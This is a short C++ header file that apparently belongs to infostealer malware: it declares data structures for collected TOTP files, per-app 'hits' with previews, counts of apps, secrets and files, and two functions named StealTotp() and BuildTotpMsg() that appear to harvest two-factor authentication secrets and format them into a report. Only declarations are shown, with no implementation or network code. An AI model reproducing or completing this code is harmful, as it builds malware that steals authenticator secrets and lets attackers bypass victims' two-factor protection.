#pragma once
#include <string>
#include <vector>
#include <cstdint>

struct TotpFile {
    std::string path;
    std::vector<uint8_t> data;
};

struct TotpHit {
    std::string app;
    std::string source;
    std::string preview;
    TotpFile file;
};

struct TotpOut {
    bool found = false;
    long napps = 0;
    long nsecrets = 0;
    long nfiles = 0;
    std::vector<TotpHit> hits;
    std::string summary;
};

TotpOut StealTotp();
std::string BuildTotpMsg(const TotpOut& t);
